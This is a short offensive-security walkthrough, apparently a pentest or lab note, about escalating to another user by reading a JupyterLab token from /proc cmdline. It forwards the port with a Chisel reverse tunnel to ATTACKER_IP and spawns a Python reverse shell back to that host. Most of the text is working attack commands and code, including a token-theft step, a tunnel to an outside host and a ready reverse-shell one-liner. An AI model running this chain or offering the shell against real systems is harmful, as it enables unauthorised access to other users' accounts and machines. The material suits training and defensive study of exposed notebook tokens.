# Jupyter token exposed in process arguments

## Find the notebook service

From a lower privileged shell, inspect processes and loopback listeners. The observed JupyterLab process ran as another user on `127.0.0.1:8888` with a `--ServerApp.token=` argument. The process listing shortened the token; reading `/proc/PID/cmdline` exposed the full value.

```bash
ps -elf --forest
netstat -antpu || ss -antpu
cat /proc/JUPYTER_PID/cmdline
```

```text
... jupyter-lab --ip=127.0.0.1 --port=8888 --notebook-dir=/home/USER/notebooks --ServerApp.token=FULL_TOKEN ...
```

## Reach the loopback UI

The observed [Chisel reverse forward](tunneling-pivoting/chisel.md) exposed the Jupyter port on the operator's machine:

```bash
# Operator
./chisel server --port 8080 --reverse

# Target
./chisel client ATTACKER_IP:8080 R:8888:127.0.0.1:8888
```

Open `http://127.0.0.1:8888/login?next=%2Flab%3F`, enter the full token, and open the Python console. A Python socket shell run in that console produced a callback in the Jupyter user's notebook directory:

```python
import sys,socket,os,pty
s=socket.socket();s.connect(("ATTACKER_IP",80));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("sh")
```

```text
pwd
/home/USER/notebooks
```
